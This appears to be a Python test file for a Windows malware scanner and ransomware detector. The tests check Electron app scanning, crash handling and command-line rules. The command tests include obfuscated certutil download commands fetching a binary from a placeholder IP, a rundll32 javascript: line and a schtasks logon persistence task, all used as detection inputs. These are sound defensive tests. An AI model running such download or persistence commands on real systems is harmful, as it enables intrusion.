# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Ways around the scanner, the command rules and the ransomware watch, and false alarms, found in the third review
(2026-12-22). Each test failed before its fix. The files are harmless ones made here, the commands are only rated as
text, and telling words are put together from pieces."""
import json
import os
import random
import struct
import subprocess
import threading
import time
import unittest
from unittest import mock

from tests import _env
from tests import test_electron_code as TE
from tests import test_filecheck as TF
from tests.test_commands import SYS32, finding, rate
from tests.test_dotnet_bundle import SIG, host
from tests.test_fp_fixes import pe
import engine as E
import filecheck as F
import gatekeeper as GK
import protect as P
import ransom as R
import singularity as SG

BAD = TE.STORES + TE.HOOK
ENDLESS = b'{"files":{"a":{"offset":"0","size":1e999}}}'
CU, UC = 'cert' + 'util', '-url' + 'cache'


class ElectronCode(TE.Base):
    def found(self, **files):
        """The rating of an Electron program with these files next to it (_ in a name stands for \\)."""
        exe = self.write('App.exe', TE.EXE)
        for name, data in files.items():
            self.write(name, data)
        return self.rate(exe)

    def test_a_list_with_impossible_numbers(self):
        r = self.found(**{r'resources\app.asar': TE.asar({'main.js': BAD}), r'resources\zz.asar': TE.asar({}, ENDLESS)})
        self.assertEqual(r['app_code'], 47, r['reasons'])
        self.assertTrue(r['incomplete'])
        self.assertTrue(self.rate(os.path.join(self.dir, r'resources\zz.asar'))['incomplete'])

    def test_code_in_other_places(self):
        main = "require('../lib/x.js')"
        for what, files in {
            'a folder named like an archive': {r'resources\app.asar\main.js': BAD},
            'a folder next to the app': {r'resources\app\main.js': main, r'resources\lib\x.js': BAD},
            'a page in UTF-16': {r'resources\app\main.js': main, r'resources\app\a.html': ('<script>' + BAD).encode('utf-16')},
            'a page in UTF-16, packed': {r'resources\app.asar': TE.asar({'a.html': ('<script>' + BAD).encode('utf-16')})},
            'an empty folder "resources"': {r'resources\x.txt': '', r'5333c1dd67\resources\app\main.js': BAD},
            'an older version': {r'1.0.1\resources\app\main.js': BAD, r'99.0\resources\x.txt': ''},
        }.items():
            with self.subTest(what):
                self.setUp()
                self.assertEqual(self.found(**files)['app_code'], 47)

    def test_a_folder_that_cannot_be_listed(self):
        self.write(r'resources\app\lib\x.js', BAD)
        lib, user = os.path.join(self.dir, r'resources\app\lib'), os.environ['USERNAME']
        subprocess.run(['icacls', lib, '/deny', user + ':(RD)'], stdout=subprocess.DEVNULL, check=True)
        try:
            r = self.found(**{r'resources\app\main.js': "require('./lib/x.js')"})
        finally:
            subprocess.run(['icacls', lib, '/remove:d', user], stdout=subprocess.DEVNULL, check=True)
        self.assertTrue(r['incomplete'])
        self.assertIsNone(r['app_keys'], 'a result that says "not all" must not be remembered as clean')

    def test_an_app_without_its_code(self):
        r = self.found()
        self.assertTrue(r['incomplete'])
        self.assertTrue(any('own code was not found' in t for _, t, _ in r['reasons']), r['reasons'])

    def test_folders_that_point_back(self):
        """Two links to the folder they are in made the check run without end."""
        self.write(r'resources\app\main.js', 'x')
        app = os.path.join(self.dir, r'resources\app')
        for n in 'ab':
            subprocess.run(['cmd', '/c', 'mklink', '/J', os.path.join(app, n), app], stdout=subprocess.DEVNULL, check=True)
        looks, real = [0], os.scandir

        def count(p='.'):
            looks[0] += 1
            if looks[0] > 300:
                raise SystemExit
            return real(p)
        done = []
        with mock.patch.object(os, 'scandir', count):
            t = threading.Thread(target=lambda: done.append(self.found()), daemon=True)
            t.start()
            t.join(20)
        for n in 'ab':
            os.rmdir(os.path.join(app, n))
        self.assertTrue(done, f'{looks[0]} folders listed and not finished')
        self.assertTrue(done[0]['incomplete'])

    ADDON = pe(['VirtualAllocEx', 'WriteProcessMemory', 'CreateRemoteThread', 'SetWindowsHookExW', 'GetAsyncKeyState'], dll=True)

    def test_an_add_on_that_rates_high(self):
        self.assertIn(self.rate(self.write('x.node', self.ADDON))['level'], ('high', 'critical'))
        for where, data in ((r'resources\app\x.node', self.ADDON), (r'resources\app\x.dat', self.ADDON),
                            (r'resources\app.asar', TE.asar({'main.js': 'x', 'lib/x.node': self.ADDON}))):
            # (the .dat one is known by a mark in it; adding a real one would change how the test file rates)
            with self.subTest(where), mock.patch.object(E.AddOns, 'MARKS', (b'CreateRemoteThread',)):
                self.setUp()
                r = self.found(**{r'resources\app\main.js': "require('./x.node')", where: data})
                self.assertEqual(r['app_code'], 19, r['reasons'])
                self.assertTrue(any('add-on' in t for _, t, _ in r['reasons']))
        self.setUp()
        r = self.found(**{r'resources\app\main.js': 'x', r'resources\app\x.node': pe(['MessageBoxW'], dll=True),
                          r'resources\app\tool.dll': self.ADDON})
        self.assertEqual(r['app_code'], 0, 'an ordinary add-on, and a DLL that is none, add nothing')

    def test_the_app_cannot_send_ellis_to_another_computer(self):
        for main in ('\\\\server.invalid\\share\\m.js', '//server.invalid/share/m.js', 'C:\\Windows\\win.ini', '..\\..\\..\\x.js'):
            exe = self.write('App.exe', TE.EXE)
            self.write(r'resources\app\package.json', json.dumps({'main': main}))
            seen, real = [], os.stat

            def spy(p, *a, **k):
                if not str(p).lower().startswith(self.dir.lower()):
                    seen.append(str(p))
                return real(p, *a, **k)
            with mock.patch.object(E.os, 'stat', spy):
                E.app_code_stamp(exe)
            self.assertEqual(seen, [], main)
        self.write(r'resources\app\package.json', '{"main": "lib/start"}')
        before = E.app_code_stamp(exe)
        self.write(r'resources\app\lib\start.js', 'x')
        self.assertNotEqual(E.app_code_stamp(exe), before, 'the file that starts the app still counts')


class ACheckThatCrashed(unittest.TestCase):
    def judge(self, r):
        win = mock.Mock()
        win.open.return_value, win.suspend.return_value, win.gone.return_value = 5, True, False
        g = GK.Gate(lambda: 'block', lambda path, why: r, lambda *a, **k: None, lambda *a: None, win=win,
                    ask=lambda i: 'later', signed=lambda p: False)
        p = os.path.join(_env.work_dir('crashed'), 'App.exe')
        with open(p, 'wb') as f:
            f.write(b'MZ')
        it = {'h': None, 'pid': 77, 'path': p, 'name': 'App.exe', 'at': time.time(), 'state': 'checking', 'mode': 'block',
              'key': GK._pkey(p)}
        g.pause(it)
        g.judge(it)
        return bool(g.held), bool(g.cleared)

    def test_gatekeeper_asks(self):
        for error in (OverflowError('x'), ValueError('x'), RecursionError('x')):
            with self.subTest(error.__class__.__name__), mock.patch.object(E, 'analyze_blob', side_effect=error):
                p = os.path.join(_env.work_dir('crash'), 'a.exe')
                with open(p, 'wb') as f:
                    f.write(pe(['MessageBoxW']))
                r = list(E.scan_files([p], {'defender': False}, total=1))[0]
                self.assertTrue(r['crashed'] and r['error'])
                self.assertEqual(self.judge(r), (True, False))
                self.assertEqual(r['verdict'] == 'No threats found', False)
        # a file that could not be read was not checked either; a clean one goes on
        self.assertEqual(self.judge(dict(E.new_result('x'), error='in use')), (True, False))
        self.assertEqual(self.judge(E.new_result('x')), (False, True))


class DotnetMark(unittest.TestCase):
    def test_the_mark_alone_excuses_nothing(self):
        d, img = _env.work_dir('host'), host()
        ratings = []
        for name in ('without.exe', 'with.exe'):
            with open(os.path.join(d, name), 'wb') as f:
                f.write(img)
            ratings.append(E.finalize(E.analyze_file(os.path.join(d, name)))['score'])
            img[0x1600 + 8:0x1600 + 8 + len(SIG)] = SIG
        self.assertEqual(*ratings)


class Commands(unittest.TestCase):
    def test_other_ways_to_write_them(self):
        web = 'http://203.0.113.5/a.bin'
        for cmd in (f'{CU} {UC} -f {web} delete.txt', f'{CU} {UC} -f {web} "delete me.txt"', f'{CU} -url""cache -f {web} a.bin',
                    f'{CU} -ur"lc"ache -f {web} a.bin', 'rundll32.exe java""script:x',
                    'schtasks /create /tn U /sc onlogon /tr "wscript.exe C:/Users/Public/a.vbs"',
                    'schtasks /create /tn U /sc onlogon /tr "wscript.exe %public%/a.vbs"'):
            self.assertIn(finding(cmd), ('medium', 'high', 'critical'), cmd)

    def test_everyday_ones(self):
        web = 'http://crl.example.com/a.crl'
        for cmd in (f'{CU} {UC} {web} delete', f'{CU} {UC} "{web}" "delete"', f'{CU} {UC} {web} delete >nul', f'{CU} {UC} {web} delete&exit',
                    'schtasks /create /tn "Back up" /sc daily /tr "C:/Program Files/Tool/tool.exe --out=D:/backup"',
                    'cmd.exe /c copy "C:\\a b\\c.txt" D:/x/'):
            self.assertIsNone(finding(cmd), (cmd, rate(cmd)['reasons']))

    def test_the_longest_command_windows_allows(self):
        """Started paused, so that it never runs."""
        exe = os.path.join(SYS32, 'cmd.exe')
        for total in (32758, 32766):
            line = f'{exe} /d /c rem '
            c = subprocess.Popen(line + 'x' * (total - len(line)), creationflags=0x4 | E.NOWIN)
            try:
                self.assertEqual(len(P.S.proc_path_cmd(c.pid)[1]), total)
            finally:
                c.kill()
                c.wait(10)

    def test_a_second_command_of_the_same_tool(self):
        m, shown, logs, toasts, births = P.Monitor.__new__(P.Monitor), [], [], [], []
        m.settings, m.dedup, m.emit = {'notify': True}, SG.Dedup(), lambda e: shown.append(e['detail'])
        m.commands = P.CommandWatch(lambda: True, threading.Event())

        def run(*files):
            for x in files:
                births.append(1)
                m.commands.notes.append(({'pid': 90001, 'ppid': 4, 'name': CU + '.exe', 'path': os.path.join(SYS32, CU + '.exe'),
                                          'cmd': f'{CU} {UC} -f http://files.example.com/{x} a.txt' if x else '', 'born': len(births)}, {}))
                m.judge_commands({})
        with mock.patch.object(P, 'log_event', lambda *a: logs.append(a)), mock.patch.object(P, 'history_add', lambda *a: None), \
                mock.patch.object(P, 'toast', lambda *a, **k: toasts.append(a)), \
                mock.patch.object(P, 'quiet_now', lambda: False):       # (a game in full screen on this PC holds them back)
            run('first', 'second', 'first')
            self.assertEqual(len(shown), 2, shown)
            self.assertIn('/second', shown[1])
            run(*map(str, range(20)))
            m.tell_waiting()
            self.assertEqual((len(shown), len(toasts)), (22, 1), 'all are listed, and one notification is about them all')
            self.assertIn('22 different commands', toasts[0][1])
            run('')
            self.assertIn('could not be read', logs[-1][1])


class Clock:
    t = 1000.0

    def __call__(self):
        return self.t


class Ransom(unittest.TestCase):
    def setUp(self):
        self.dir, self.alarms, self.clock = _env.work_dir('ransom-third'), [], Clock()
        self.det = R.Detector(lambda *a: self.alarms.append(a), clock=self.clock)

    def put(self, name, data):
        p = os.path.join(self.dir, name)
        with open(p, 'wb') as f:
            f.write(data)
        return p

    def later(self, seconds=5):
        self.clock.t += seconds
        self.det.look_inside(30)

    def test_a_damaged_copy_put_in_place_of_the_file(self):
        """The copy is a new file for Windows, so its age said "new" and nothing further in was checked."""
        for i in range(12):
            rnd = random.Random(i)
            p = self.put(f'doc{i}.docx', TF.docx(rnd))
            tmp = self.put(f'doc{i}.docx~', TF.after_start(TF.docx(random.Random(i)), rnd))
            os.replace(tmp, p)
            self.det.removed(p)                     # what Windows reports for it
            self.det.renamed(tmp, p)
            self.det.written(p)
        self.later()
        self.assertEqual(len(self.alarms), 1)

    def test_the_original_is_renamed_before_it_is_deleted(self):
        for i in range(12):
            p = os.path.join(self.dir, f'doc{i}.docx')
            self.put(f'doc{i}.docx', TF.docx(random.Random(i)))
            self.det.written(self.put(f'doc{i}.docx.locked', random.Random(i).randbytes(30000)))
            z = os.path.join(self.dir, f'ZZZZ{i}.ZZZ')
            os.replace(p, z)
            self.det.renamed(p, z)
            os.remove(z)
            self.det.removed(z)
        self.later()
        self.assertEqual(len(self.alarms), 1)

    def test_a_game_that_saves_with_a_picture(self):
        """The picture is deleted and made again at each save, or the oldest of a few is replaced by a new one."""
        for names in (lambda i: ('autosave.png', 'autosave.png'), lambda i: (f'shot{i - 3:03}.png', f'shot{i:03}.png')):
            self.setUp()
            for i in range(3, 25):
                old, new = names(i)
                p = os.path.join(self.dir, old)
                if os.path.exists(p):
                    os.remove(p)
                    self.det.removed(p)
                self.det.written(self.put(new, TF.png(random.Random(i))))
                self.det.written(self.put(f'save_{i:03}.sav', random.Random(i).randbytes(50000)))
                for _ in range(3):
                    self.later(2)
                self.clock.t += 1200
            self.assertEqual(self.alarms, [])

    def test_the_number_is_of_files(self):
        for i in range(10):
            p = self.put(f'doc{i}.docx', random.Random(i).randbytes(30000))
            for _ in range(4):
                self.det.written(p)
        self.assertTrue(self.alarms[0][0].startswith('10 of your files'), self.alarms[0][0])


class PhotoWithAFilm(unittest.TestCase):
    """Phones put a short film behind the picture."""

    def film(self, rnd, n):
        return struct.pack('>I', 24) + b'ftypmp42' + bytes(12) + struct.pack('>I', n + 8) + b'mdat' + rnd.randbytes(n)

    def test_whole_and_damaged(self):
        for photo, film in ((30000, 900000), (300000, 200000), (200000, 300000), (3 << 20, 2 << 20)):
            rnd = random.Random(photo)
            whole = TF.jpg(rnd, photo) + self.film(rnd, film)
            self.assertEqual(TF.ask('jpg', whole), '', (photo, film))
            if photo > 100000:
                cut = photo // 3
                bad = whole[:cut] + rnd.randbytes(photo // 3 * 2 - 100) + whole[cut + photo // 3 * 2 - 100:]
                self.assertTrue(TF.ask('jpg', bad), (photo, film))
        self.assertTrue(F.BUDGET)


if __name__ == '__main__':
    unittest.main()
